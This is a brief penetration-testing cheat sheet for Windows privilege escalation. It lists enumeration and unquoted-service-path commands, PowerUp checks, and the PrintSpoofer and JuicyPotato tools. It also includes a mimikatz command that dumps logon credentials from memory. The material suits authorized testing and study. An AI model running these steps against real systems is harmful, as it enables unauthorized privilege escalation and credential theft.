# Windows Privilege Escalation Reference
Tags: privilege escalation, Windows, SeImpersonate, PrintSpoofer, JuicyPotato, mimikatz, PowerUp, privesc

## Enumeration
- `whoami /all` (check privileges)

## PowerUp
- `. .\PowerUp.ps1; Invoke-AllChecks`

## SeImpersonatePrivilege
- PrintSpoofer or JuicyPotato

## Unquoted Service Paths
- `wmic service get name,pathname | findstr /i /v "c:\windows"`

## Credential Dumping
- `mimikatz sekurlsa::logonpasswords`
